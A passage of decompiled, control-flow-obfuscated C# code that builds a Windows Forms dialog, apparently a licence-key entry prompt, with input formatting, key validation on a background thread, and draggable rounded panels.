									thread = new Thread([MethodImpl(MethodImplOptions.NoInlining)] () =>
									{
										_aG._Sg._mk mk = default;
										while (true)
										{
											int num32 = 1606961644;
											while (true)
											{
												uint num33;
												switch ((num33 = (uint)(num32 ^ 0x4CAA206E)) % 6)
												{
												case 3u:
													break;
												case 4u:
													mk = new _aG._Sg._mk();
													num32 = (int)(num33 * 1706137376) ^ -311959420;
													continue;
												case 1u:
													mk._yL = null;
													num32 = (int)(num33 * 1531476241) ^ -414969056;
													continue;
												case 2u:
													mk._XK = CS_0024_003C_003E8__locals318._lC;
													num32 = ((int)num33 * -938442845) ^ 0x295133AD;
													continue;
												case 0u:
													mk._PH = CS_0024_003C_003E8__locals318;
													num32 = ((int)num33 * -1446285046) ^ 0x54E2038E;
													continue;
												default:
													mk._BA = false;
													try
													{
														mk._BA = _dj._cE(CS_0024_003C_003E8__locals318._sC, CS_0024_003C_003E8__locals318._9j, out mk._yL);
													}
													catch (Exception ex)
													{
														while (true)
														{
															IL_00b6:
															int num34 = 1221626709;
															while (true)
															{
																switch ((num33 = (uint)(num34 ^ 0x4CAA206E)) % 4)
																{
																case 0u:
																	break;
																default:
																	goto end_IL_00bb;
																case 3u:
																	mk._BA = false;
																	num34 = ((int)num33 * -1658298986) ^ 0x4E983996;
																	continue;
																case 2u:
																	mk._yL = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1846892530) + ex.Message;
																	num34 = 1432205695;
																	continue;
																case 1u:
																	goto end_IL_00bb;
																}
																goto IL_00b6;
																continue;
																end_IL_00bb:
																break;
															}
															break;
														}
													}
													try
													{
														CS_0024_003C_003E8__locals318._lC._3f.BeginInvoke(new Action(mk._aC));
														return;
													}
													catch
													{
														return;
													}
												}
												break;
											}
										}
									});
									num27 = ((int)num28 * -365548693) ^ -2096808235;
									continue;
								case 9u:
								{
									CS_0024_003C_003E8__locals318._sC = ((CS_0024_003C_003E8__locals309._QD.Text == null) ? "" : CS_0024_003C_003E8__locals309._QD.Text.Trim());
									int num31;
									if (CS_0024_003C_003E8__locals309._lc)
									{
										num27 = 277996974;
										num31 = num27;
									}
									else
									{
										num27 = 839394075;
										num31 = num27;
									}
									continue;
								}
								case 6u:
									thread.Start();
									num27 = ((int)num28 * -773620897) ^ -345192008;
									continue;
								case 3u:
									CS_0024_003C_003E8__locals309._II(obj: true);
									CS_0024_003C_003E8__locals309._Oi(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(2027678398), _2G);
									num27 = 36433348;
									continue;
								case 8u:
									CS_0024_003C_003E8__locals318._lC = CS_0024_003C_003E8__locals309;
									num27 = (int)((num28 * 905716329) ^ 0x5FAA9425);
									continue;
								case 5u:
									return;
								case 4u:
									thread.IsBackground = true;
									num27 = ((int)num28 * -309991223) ^ -1484343361;
									continue;
								case 1u:
								{
									CS_0024_003C_003E8__locals318._9j = _Dd(CS_0024_003C_003E8__locals309._3f, CS_0024_003C_003E8__locals309._QD.Text);
									int num29;
									int num30;
									if (CS_0024_003C_003E8__locals318._9j == null)
									{
										num29 = 718905098;
										num30 = num29;
									}
									else
									{
										num29 = 416942447;
										num30 = num29;
									}
									num27 = num29 ^ ((int)num28 * -1374051783);
									continue;
								}
								case 0u:
									return;
								}
								break;
							}
						}
					};
					CS_0024_003C_003E8__locals309._3f.KeyDown += (object obj2, KeyEventArgs e) =>
					{
						if (e.KeyCode == Keys.Escape)
						{
							while (true)
							{
								int num27 = -984064590;
								while (true)
								{
									uint num28;
									switch ((num28 = (uint)(num27 ^ -157958115)) % 5)
									{
									case 0u:
										break;
									default:
										return;
									case 3u:
									{
										int num29;
										int num30;
										if (!CS_0024_003C_003E8__locals309._lc)
										{
											num29 = 470218632;
											num30 = num29;
										}
										else
										{
											num29 = 228992011;
											num30 = num29;
										}
										num27 = num29 ^ (int)(num28 * 1840160594);
										continue;
									}
									case 4u:
										CS_0024_003C_003E8__locals309._3f.Close();
										num27 = (int)(num28 * 762123938) ^ -683872317;
										continue;
									case 1u:
										CS_0024_003C_003E8__locals309._3f.DialogResult = DialogResult.Cancel;
										num27 = (int)(num28 * 1419732743) ^ -742127021;
										continue;
									case 2u:
										return;
									}
									break;
								}
							}
						}
					};
					num = ((int)num2 * -2059669053) ^ 0x1C65B70C;
					continue;
				case 39u:
					num = (int)((num2 * 1898372201) ^ 0x3CEAD351);
					continue;
				case 58u:
					CS_0024_003C_003E8__locals309._Le.Font = new Font(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-226888411), 15f, FontStyle.Bold);
					num = -759955052;
					continue;
				case 55u:
					CS_0024_003C_003E8__locals309._Xg.Paint += (object obj2, PaintEventArgs e) =>
					{
						e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
						GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, CS_0024_003C_003E8__locals309._Xg.Width - 1, CS_0024_003C_003E8__locals309._Xg.Height - 1), 12);
						if (!CS_0024_003C_003E8__locals309._Tm)
						{
							goto IL_003d;
						}
						Color ae = _2G;
						goto IL_006f;
						IL_006f:
						Pen pen = new Pen(ae, CS_0024_003C_003E8__locals309._Tm ? 2f : 1f);
						e.Graphics.DrawPath(pen, graphicsPath);
						int num27 = 741795474;
						goto IL_0042;
						IL_003d:
						num27 = 1548976304;
						goto IL_0042;
						IL_0042:
						while (true)
						{
							uint num28;
							switch ((num28 = (uint)(num27 ^ 0x7370834D)) % 4)
							{
							case 0u:
								break;
							default:
								return;
							case 1u:
								goto IL_0063;
							case 3u:
								pen.Dispose();
								graphicsPath.Dispose();
								num27 = (int)((num28 * 1022656458) ^ 0x57807FF9);
								continue;
							case 2u:
								return;
							}
							break;
						}
						goto IL_003d;
						IL_0063:
						ae = _ae;
						goto IL_006f;
					};
					num = ((int)num2 * -876999056) ^ -853978050;
					continue;
				case 18u:
					CS_0024_003C_003E8__locals309._Yj.Controls.Add(CS_0024_003C_003E8__locals309._Sf);
					num = ((int)num2 * -1990106308) ^ 0x2E786294;
					continue;
				case 92u:
					CS_0024_003C_003E8__locals309._Xg.Controls.Add(CS_0024_003C_003E8__locals309._rj);
					num = (int)((num2 * 1751453083) ^ 0x7BD0F34A);
					continue;
				case 83u:
					CS_0024_003C_003E8__locals309._oB(text2, _le, _4H);
					num = -1102311256;
					continue;
				case 52u:
					CS_0024_003C_003E8__locals309._3f.Font = font5;
					num = (int)((num2 * 605542528) ^ 0x69D9586B);
					continue;
				case 41u:
					CS_0024_003C_003E8__locals309._rj.BackColor = backColor;
					num = ((int)num2 * -607404481) ^ -628046456;
					continue;
				case 19u:
					panel2.Controls.Add(label6);
					num = ((int)num2 * -1732691380) ^ -2133392001;
					continue;
				case 13u:
					CS_0024_003C_003E8__locals309._Oi = (string text3, Color foreColor) =>
					{
						CS_0024_003C_003E8__locals309._CB.Text = ((text3 == null) ? "" : text3);
						while (true)
						{
							int num27 = 1537148267;
							while (true)
							{
								uint num28;
								switch ((num28 = (uint)(num27 ^ 0x20C095A4)) % 4)
								{
								case 0u:
									break;
								default:
									return;
								case 3u:
									CS_0024_003C_003E8__locals309._CB.ForeColor = foreColor;
									num27 = (int)(num28 * 1239318707) ^ -7086805;
									continue;
								case 2u:
									CS_0024_003C_003E8__locals309._RC.ForeColor = foreColor;
									num27 = ((int)num28 * -656325804) ^ -570944667;
									continue;
								case 1u:
									return;
								}
								break;
							}
						}
					};
					num = ((int)num2 * -448324640) ^ -273577022;
					continue;
				case 119u:
					panel = new Panel();
					panel.Location = new Point(0, 0);
					num = ((int)num2 * -1901402148) ^ -10981400;
					continue;
				case 59u:
					font = new Font(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-808905496), 10.5f, FontStyle.Bold);
					num = -1904092255;
					continue;
				case 31u:
					CS_0024_003C_003E8__locals309._tC = null;
					num = ((int)num2 * -739838037) ^ 0x34F53AF6;
					continue;
				case 118u:
					panel4.Size = new Size(4, 20);
					panel4.BackColor = _oi;
					num = (int)((num2 * 2075068270) ^ 0x6222F5FB);
					continue;
				case 88u:
					CS_0024_003C_003E8__locals309._3f = new Form();
					num = (int)(num2 * 1937321018) ^ -227986882;
					continue;
				case 38u:
					CS_0024_003C_003E8__locals309._QD.CharacterCasing = CharacterCasing.Upper;
					CS_0024_003C_003E8__locals309._QD.Location = new Point(12, 6);
					num = (int)((num2 * 964637463) ^ 0x1902FA75);
					continue;
				case 64u:
					_XL(CS_0024_003C_003E8__locals309._Pe, !_dj._Pc(CS_0024_003C_003E8__locals309._QD.Text));
					num = -400699323;
					continue;
				case 62u:
					CS_0024_003C_003E8__locals309._Le = _RK((_dj._xh == 2) ? _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-178171316) : _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1080611542), CS_0024_003C_003E8__locals309._KF, num23, CS_0024_003C_003E8__locals309._si, 34, _2G, ContentAlignment.MiddleCenter);
					num = -613937487;
					continue;
				case 73u:
					CS_0024_003C_003E8__locals309._QD.KeyDown += (object obj2, KeyEventArgs e) =>
					{
						if (e.KeyCode == Keys.Return)
						{
							while (true)
							{
								int num27 = -1796705824;
								while (true)
								{
									uint num28;
									switch ((num28 = (uint)(num27 ^ -1185558262)) % 4)
									{
									case 3u:
										break;
									default:
										return;
									case 2u:
										e.SuppressKeyPress = true;
										num27 = ((int)num28 * -501533619) ^ 0x6B345C59;
										continue;
									case 1u:
										CS_0024_003C_003E8__locals309._WH(null, EventArgs.Empty);
										num27 = ((int)num28 * -852944746) ^ -739473056;
										continue;
									case 0u:
										return;
									}
									break;
								}
							}
						}
					};
					CS_0024_003C_003E8__locals309._OB = false;
					num = ((int)num2 * -369563843) ^ -2135501658;
					continue;
				case 54u:
					CS_0024_003C_003E8__locals309._3f.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1408945939);
					CS_0024_003C_003E8__locals309._3f.Width = num3;
					num = -80738350;
					continue;
				case 37u:
					panel3.Size = new Size(3, 24);
					panel3.BackColor = _2G;
					num = ((int)num2 * -1954293757) ^ -1182509942;
					continue;
				case 15u:
					CS_0024_003C_003E8__locals309._Yj.BackColor = _4E;
					num = ((int)num2 * -124617515) ^ 0x799C1523;
					continue;
				case 117u:
					panel3.Location = new Point(0, 12);
					num = (int)((num2 * 1197154330) ^ 0x30A60A0E);
					continue;
				case 0u:
					CS_0024_003C_003E8__locals309._3f.Controls.Add(panel2);
					num = ((int)num2 * -293299902) ^ 0x264D423C;
					continue;
				case 42u:
					label3 = _RK(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(2020054568), 46, 14, 120, 20, _7d, ContentAlignment.MiddleLeft);
					num = -1517695996;
					continue;
				case 10u:
					CS_0024_003C_003E8__locals309._3f.Controls.Add(value);
					num = ((int)num2 * -1774676064) ^ -622204910;
					continue;
				case 49u:
				{
					int num26;
					if (text2.Length == 0)
					{
						num = -1203421487;
						num26 = num;
					}
					else
					{
						num = -869067444;
						num26 = num;
					}
					continue;
				}
				case 5u:
				{
					int num24;
					int num25;
					if (P_2.Length <= 0)
					{
						num24 = 631237491;
						num25 = num24;
					}
					else
					{
						num24 = 315479139;
						num25 = num24;
					}
					num = num24 ^ ((int)num2 * -1852863220);
					continue;
				}
				case 43u:
					num = (int)(num2 * 292027652) ^ -1246550044;
					continue;
				case 2u:
					CS_0024_003C_003E8__locals309._QD.Size = new Size(CS_0024_003C_003E8__locals309._si - 60, 20);
					CS_0024_003C_003E8__locals309._rj.Controls.Add(CS_0024_003C_003E8__locals309._QD);
					num = ((int)num2 * -1405514700) ^ -1178174294;
					continue;
				case 97u:
					CS_0024_003C_003E8__locals309._Bk.Controls.Add(label2);
					num = (int)((num2 * 1017479808) ^ 0x374D71AF);
					continue;
				case 89u:
					CS_0024_003C_003E8__locals309._rj.Size = new Size(CS_0024_003C_003E8__locals309._si - 36, 32);
					num = (int)((num2 * 1470710773) ^ 0x35E92CA8);
					continue;
				case 99u:
					_4h = [MethodImpl(MethodImplOptions.NoInlining)] (Control control, int x, int y, string text3) =>
					{
						Panel panel5 = new Panel();
						GraphicsPath graphicsPath = default;
						Label label7 = default;
						while (true)
						{
							int num27 = -603218497;
							while (true)
							{
								uint num28;
								switch ((num28 = (uint)(num27 ^ -535706035)) % 10)
								{
								case 9u:
									break;
								case 0u:
									panel5.BackColor = _oi;
									graphicsPath = new GraphicsPath();
									graphicsPath.AddEllipse(0, 0, 18, 18);
									num27 = ((int)num28 * -216675881) ^ 0x13C3BDEA;
									continue;
								case 7u:
									panel5.Region = new Region(graphicsPath);
									graphicsPath.Dispose();
									num27 = (int)(num28 * 1953675483) ^ -2094483541;
									continue;
								case 3u:
									label7 = _RK(text3, 0, -1, 18, 18, _qL, ContentAlignment.MiddleCenter);
									num27 = ((int)num28 * -1200883184) ^ -874959997;
									continue;
								case 5u:
									panel5.Size = new Size(18, 18);
									num27 = ((int)num28 * -268409844) ^ 0x6FFFB8E1;
									continue;
								case 1u:
									panel5.Controls.Add(label7);
									num27 = (int)(num28 * 237940258) ^ -240452969;
									continue;
								case 2u:
									control.Controls.Add(panel5);
									num27 = ((int)num28 * -1323286947) ^ -800008135;
									continue;
								case 4u:
									panel5.Location = new Point(x, y);
									num27 = ((int)num28 * -868697082) ^ 0x703B71F6;
									continue;
								case 6u:
									label7.Font = new Font(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-808905496), 9f, FontStyle.Bold);
									num27 = -1643427588;
									continue;
								default:
									return panel5;
								}
								break;
							}
						}
					};
					num = (int)((num2 * 353772541) ^ 0x16A98DAB);
					continue;
				case 91u:
					CS_0024_003C_003E8__locals309._CB = _RK("", CS_0024_003C_003E8__locals309._KF + 16, num8, CS_0024_003C_003E8__locals309._si - 16, 30, _FC, ContentAlignment.MiddleLeft);
					CS_0024_003C_003E8__locals309._3f.Controls.Add(CS_0024_003C_003E8__locals309._CB);
					num17 = 296 + num9;
					num = (int)((num2 * 2032026910) ^ 0x4868D32E);
					continue;
				case 84u:
					CS_0024_003C_003E8__locals309._2d = _1f(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1719078845), CS_0024_003C_003E8__locals309._KF, num17, 132, 46, 3);
					CS_0024_003C_003E8__locals309._3f.Controls.Add(CS_0024_003C_003E8__locals309._2d);
					num = -431807384;
					continue;
				case 9u:
					func = (int y, int height) =>
					{
						Panel panel5 = new Panel();
						while (true)
						{
							int num27 = -445883648;
							while (true)
							{
								uint num28;
								switch ((num28 = (uint)(num27 ^ -1534966170)) % 6)
								{
								case 3u:
									break;
								case 4u:
									CS_0024_003C_003E8__locals309._3f.Controls.Add(panel5);
									num27 = ((int)num28 * -2024258940) ^ 0x7E60182C;
									continue;
								case 1u:
									panel5.BackColor = _Ve;
									num27 = (int)((num28 * 980340259) ^ 0x4A46B762);
									continue;
								case 5u:
									panel5.Region = new Region(_Nd(new Rectangle(0, 0, CS_0024_003C_003E8__locals309._si, height), 12));
									num27 = ((int)num28 * -970675054) ^ 0x902016A;
									continue;
								case 2u:
									panel5.Location = new Point(CS_0024_003C_003E8__locals309._KF, y);
									panel5.Size = new Size(CS_0024_003C_003E8__locals309._si, height);
									num27 = (int)((num28 * 502283717) ^ 0x276E8A35);
									continue;
								default:
									return panel5;
								}
								break;
							}
						}
					};
					num = (int)((num2 * 266205275) ^ 0x67E8B676);
					continue;
				case 65u:
					CS_0024_003C_003E8__locals309._Xg.Click += delegate
					{
						try
						{
							CS_0024_003C_003E8__locals309._QD.Focus();
						}
						catch
						{
						}
					};
					num = ((int)num2 * -1335763893) ^ -860770510;
					continue;
				case 79u:
					CS_0024_003C_003E8__locals309._QD.Text = _dj._OI(P_3);
					num = (int)(num2 * 380361930) ^ -983602666;
					continue;
				case 32u:
					CS_0024_003C_003E8__locals309._Tm = false;
					num = (int)(num2 * 913427769) ^ -655688706;
					continue;
				case 78u:
					CS_0024_003C_003E8__locals309._Pe.Click += CS_0024_003C_003E8__locals309._WH;
					num = ((int)num2 * -1701632820) ^ -71106072;
					continue;
				case 16u:
					num23 = num10 + 48;
					num = (int)((num2 * 1241337956) ^ 0x74D03231);
					continue;
				case 57u:
					return null;
				case 112u:
					CS_0024_003C_003E8__locals309._3f.Controls.Add(panel4);
					num = (int)((num2 * 421329591) ^ 0x629331EA);
					continue;
				case 85u:
					CS_0024_003C_003E8__locals309._Yj = new Panel();
					CS_0024_003C_003E8__locals309._Yj.Location = new Point(CS_0024_003C_003E8__locals309._si - 122, 9);
					CS_0024_003C_003E8__locals309._Yj.Size = new Size(100, 28);
					num = ((int)num2 * -791391730) ^ -645719432;
					continue;
				case 20u:
					CS_0024_003C_003E8__locals309._3f.Controls.Add(CS_0024_003C_003E8__locals309._RC);
					num = (int)((num2 * 485622629) ^ 0x611103A2);
					continue;
				case 3u:
					CS_0024_003C_003E8__locals309._Yj.Region = new Region(_Nd(new Rectangle(0, 0, 100, 28), 14));
					CS_0024_003C_003E8__locals309._Xg.Controls.Add(CS_0024_003C_003E8__locals309._Yj);
					CS_0024_003C_003E8__locals309._Sf = _RK(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1095990349), 0, 0, 100, 28, _FC, ContentAlignment.MiddleCenter);
					num = -1303710258;
					continue;
				case 71u:
					CS_0024_003C_003E8__locals309._3f.MouseDown += (object obj2, MouseEventArgs e) =>
					{
						CS_0024_003C_003E8__locals309._Mh = true;
						CS_0024_003C_003E8__locals309._zl = e.X;
						CS_0024_003C_003E8__locals309._8j = e.Y;
					};
					CS_0024_003C_003E8__locals309._3f.MouseMove += (object obj2, MouseEventArgs e) =>
					{
						if (CS_0024_003C_003E8__locals309._Mh)
						{
							while (true)
							{
								int num27 = -96967477;
								while (true)
								{
									uint num28;
									switch ((num28 = (uint)(num27 ^ -1652707563)) % 4)
									{
									case 0u:
										break;
									default:
										return;
									case 2u:
										CS_0024_003C_003E8__locals309._3f.Left += e.X - CS_0024_003C_003E8__locals309._zl;
										num27 = ((int)num28 * -863658885) ^ 0x6C422BE6;
										continue;
									case 1u:
										CS_0024_003C_003E8__locals309._3f.Top += e.Y - CS_0024_003C_003E8__locals309._8j;
										num27 = ((int)num28 * -1970362682) ^ 0xD303A98;
										continue;
									case 3u:
										return;
									}
									break;
								}
							}
						}
					};
					CS_0024_003C_003E8__locals309._3f.MouseUp += delegate
					{
						CS_0024_003C_003E8__locals309._Mh = false;
					};
					panel.MouseDown += (object obj2, MouseEventArgs e) =>
					{
						CS_0024_003C_003E8__locals309._Mh = true;
						CS_0024_003C_003E8__locals309._zl = e.X;
						CS_0024_003C_003E8__locals309._8j = e.Y;
					};
					panel.MouseMove += (object obj2, MouseEventArgs e) =>
					{
						if (CS_0024_003C_003E8__locals309._Mh)
						{
							while (true)
							{
								int num27 = -1141519392;
								while (true)
								{
									uint num28;
									switch ((num28 = (uint)(num27 ^ -1724105875)) % 4)
									{
									case 3u:
										break;
									default:
										return;
									case 1u:
										CS_0024_003C_003E8__locals309._3f.Left += e.X - CS_0024_003C_003E8__locals309._zl;
										num27 = ((int)num28 * -45857141) ^ -1886566620;
										continue;
									case 2u:
										CS_0024_003C_003E8__locals309._3f.Top += e.Y - CS_0024_003C_003E8__locals309._8j;
										num27 = (int)(num28 * 433839884) ^ -659332911;
										continue;
									case 0u:
										return;
									}
									break;
								}
							}
						}
					};
					panel.MouseUp += delegate
					{
						CS_0024_003C_003E8__locals309._Mh = false;
					};
					num = (int)((num2 * 1336550057) ^ 0x36E1661B);
					continue;
				case 95u:
					CS_0024_003C_003E8__locals309._rj = new Panel();
					CS_0024_003C_003E8__locals309._rj.Location = new Point(18, 42);
					num = (int)((num2 * 369139394) ^ 0x5FD255FA);
					continue;
				case 63u:
					num9 = 52;
					panel2 = new Panel();
					num = (int)(num2 * 975089167) ^ -825914242;
					continue;
				case 48u:
					panel4.Location = new Point(CS_0024_003C_003E8__locals309._KF, 26);
					num = (int)((num2 * 637795267) ^ 0x5E852E7F);
					continue;
				case 72u:
				{
					text2 = _dj._Kl(CS_0024_003C_003E8__locals309._QD.Text);
					int num22;
					if (CS_0024_003C_003E8__locals309._QD.Text.Length == 0)
					{
						num = -552655402;
						num22 = num;
					}
					else
					{
						num = -1213893088;
						num22 = num;
					}
					continue;
				}
				case 116u:
					CS_0024_003C_003E8__locals309._QD.TextChanged += [MethodImpl(MethodImplOptions.NoInlining)] (object obj2, EventArgs e) =>
					{
						if (CS_0024_003C_003E8__locals309._OB)
						{
							goto IL_000b;
						}
						goto IL_02e0;
						IL_000b:
						int num27 = -981539863;
						goto IL_0010;
						IL_0010:
						int num29 = default;
						string text4 = default;
						string text3 = default;
						int selectionStart = default;
						int length = default;
						while (true)
						{
							uint num28;
							switch ((num28 = (uint)(num27 ^ -2050591402)) % 27)
							{
							case 16u:
								break;
							default:
								return;
							case 23u:
								CS_0024_003C_003E8__locals309._QD.SelectionStart = num29;
								CS_0024_003C_003E8__locals309._OB = false;
								num27 = -362357376;
								continue;
							case 0u:
								CS_0024_003C_003E8__locals309._oB(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(49809423), _4E, _FC);
								num27 = -1597660611;
								continue;
							case 21u:
								CS_0024_003C_003E8__locals309._oB(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(796101254), _Rd, _Di);
								num27 = -1001227135;
								continue;
							case 7u:
								num29 = 0;
								num27 = ((int)num28 * -127410604) ^ -1531080176;
								continue;
							case 11u:
								text4 = _dj._Kl(text3);
								num27 = -1905386047;
								continue;
							case 17u:
								CS_0024_003C_003E8__locals309._oB(text4, _le, _4H);
								num27 = -1597660611;
								continue;
							case 3u:
								text3 = _dj._OI(CS_0024_003C_003E8__locals309._QD.Text);
								num27 = (int)((num28 * 1947757191) ^ 0x3140C412);
								continue;
							case 10u:
								CS_0024_003C_003E8__locals309._OB = true;
								num27 = (int)(num28 * 1621201757) ^ -689417639;
								continue;
							case 14u:
							{
								int num34;
								int num35;
								if (text3 != CS_0024_003C_003E8__locals309._QD.Text)
								{
									num34 = -1324491554;
									num35 = num34;
								}
								else
								{
									num34 = -1489782080;
									num35 = num34;
								}
								num27 = num34 ^ (int)(num28 * 1123061777);
								continue;
							}
							case 26u:
								goto IL_01bb;
							case 8u:
							{
								int num32;
								int num33;
								if (text3.Length == 0)
								{
									num32 = 2113182559;
									num33 = num32;
								}
								else
								{
									num32 = 1492219635;
									num33 = num32;
								}
								num27 = num32 ^ ((int)num28 * -806419138);
								continue;
							}
							case 25u:
								CS_0024_003C_003E8__locals309._oB(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(2072586821), _4E, _FC);
								num27 = -1597660611;
								continue;
							case 2u:
								_XL(CS_0024_003C_003E8__locals309._Pe, !_dj._Pc(text3));
								num27 = ((int)num28 * -1194958991) ^ -415090370;
								continue;
							case 4u:
								goto IL_024e;
							case 22u:
								CS_0024_003C_003E8__locals309._oB(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-175245087), _4E, _FC);
								num27 = -1830645145;
								continue;
							case 12u:
							{
								int num30;
								int num31;
								if (num29 < 0)
								{
									num30 = -1251703706;
									num31 = num30;
								}
								else
								{
									num30 = -1645223872;
									num31 = num30;
								}
								num27 = num30 ^ ((int)num28 * -677009786);
								continue;
							}
							case 1u:
								goto IL_02b7;
							case 6u:
								goto IL_02e0;
							case 20u:
								num27 = ((int)num28 * -1195494503) ^ 0x25C41442;
								continue;
							case 9u:
								num29 = text3.Length;
								num27 = ((int)num28 * -926048129) ^ 0x6A95C11A;
								continue;
							case 5u:
								goto IL_0334;
							case 18u:
								goto IL_0351;
							case 19u:
								return;
							case 15u:
								CS_0024_003C_003E8__locals309._QD.Text = text3;
								num29 = selectionStart + (text3.Length - length);
								num27 = ((int)num28 * -1825862031) ^ -486528487;
								continue;
							case 24u:
								num27 = ((int)num28 * -955992066) ^ -1419719773;
								continue;
							case 13u:
								return;
							}
							break;
							IL_0351:
							int num36;
							if (text3.Replace(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-868280995), "").Length < 32)
							{
								num27 = -1768170004;
								num36 = num27;
							}
							else
							{
								num27 = -1364279106;
								num36 = num27;
							}
							continue;
							IL_01bb:
							int num37;
							if (CS_0024_003C_003E8__locals309._lc)
							{
								num27 = -913308970;
								num37 = num27;
							}
							else
							{
								num27 = -1679449282;
								num37 = num27;
							}
							continue;
							IL_02b7:
							int num38;
							if (!(text4 == _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-331176049)))
							{
								num27 = -1343757191;
								num38 = num27;
							}
							else
							{
								num27 = -1309717663;
								num38 = num27;
							}
							continue;
							IL_0334:
							int num39;
							if (text4.Length == 0)
							{
								num27 = -1057175767;
								num39 = num27;
							}
							else
							{
								num27 = -635781712;
								num39 = num27;
							}
							continue;
							IL_024e:
							int num40;
							if (num29 > text3.Length)
							{
								num27 = -379671236;
								num40 = num27;
							}
							else
							{
								num27 = -379429492;
								num40 = num27;
							}
						}
						goto IL_000b;
						IL_02e0:
						selectionStart = CS_0024_003C_003E8__locals309._QD.SelectionStart;
						length = CS_0024_003C_003E8__locals309._QD.Text.Length;
						num27 = -1943228534;
						goto IL_0010;
					};
					num = (int)(num2 * 1190105399) ^ -1868871889;
					continue;
				case 70u:
					CS_0024_003C_003E8__locals309._Mh = false;
					CS_0024_003C_003E8__locals309._zl = 0;
					num = ((int)num2 * -1016920243) ^ -704285369;
					continue;
				case 35u:
					CS_0024_003C_003E8__locals309._rh = _1f(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-699175655), CS_0024_003C_003E8__locals309._KF + 142, num17, 88, 46, 2);
					CS_0024_003C_003E8__locals309._3f.Controls.Add(CS_0024_003C_003E8__locals309._rh);
